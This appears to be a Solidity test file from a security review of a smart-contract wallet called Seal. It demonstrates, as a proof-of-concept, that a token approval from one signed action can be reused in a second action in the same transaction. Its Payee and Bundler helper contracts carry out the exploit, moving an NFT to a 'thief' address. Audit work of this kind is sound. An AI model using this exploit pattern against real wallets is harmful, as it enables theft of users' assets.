// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {OfferMarket} from "../QuantumBoys.t.sol";

/// A contract the Seal pays in its second action. While it holds control the Seal is executing,
/// so the approval from the first action is honoured again.
contract Payee {
    OfferMarket public market;
    address public to;
    uint256 public id;

    function arm(OfferMarket m, address t, uint256 i) external {
        market = m;
        to = t;
        id = i;
    }

    receive() external payable {
        market.sweep(msg.sender, to, id);
    }
}

/// Anyone holding two of the Seal's signed actions (a relayer, or the public mempool) can put them
/// in one transaction.
contract Bundler {
    function run(
        Seal seal,
        bytes calldata pk,
        Seal.Call[] calldata c1,
        Seal.Terms calldata t1,
        bytes calldata s1,
        Seal.Call[] calldata c2,
        Seal.Terms calldata t2,
        bytes calldata s2
    ) external {
        seal.execute(c1, t1, pk, s1);
        seal.execute(c2, t2, pk, s2);
    }
}

/// REVIEW FINDING 2. Transient approvals from one signed action are honoured again in a later
/// action of the same Seal in the same transaction (QuantumBoys.t.sol claims they are dead).
/// Passes only while the bug exists.
contract SameTxApprovalRevivalTest is Base {
    function test_approvalFromAction1_usedDuringAction2_sameTx() public {
        OfferMarket market = new OfferMarket(boys);
        Seal seal = _aliceSeal();
        _mint(address(seal), 2);
        vm.deal(address(seal), 1 ether);

        // Action 1 (nonce 0): accept an offer on Boy 1 through the market (the approval stays set).
        vm.prank(bob);
        uint256 offerId = market.offer{value: 1 ether}(1);
        Seal.Call[] memory c1 = new Seal.Call[](2);
        c1[0] = Seal.Call(address(boys), 0, abi.encodeCall(IERC721.setApprovalForAll, (address(market), true)));
        c1[1] = Seal.Call(address(market), 0, abi.encodeCall(OfferMarket.accept, (offerId)));
        Seal.Terms memory t1 = _terms(0);
        bytes memory s1 = _sign(address(falcon), alicePk, seal.executeDigest(c1, t1, 0));

        // Action 2 (nonce 1): an unrelated payment to a contract.
        address thief = makeAddr("thief");
        Payee payee = new Payee();
        payee.arm(market, thief, 2);
        Seal.Call[] memory c2 = _call(address(payee), 0.01 ether, "");
        Seal.Terms memory t2 = _terms(0);
        bytes memory s2 = _sign(address(falcon), alicePk, seal.executeDigest(c2, t2, 1));

        new Bundler().run(seal, alicePk, c1, t1, s1, c2, t2, s2);
        assertEq(boys.ownerOf(1), bob);
        assertEq(boys.ownerOf(2), thief, "approval from action 1 moved Boy 2 during action 2");
    }
}
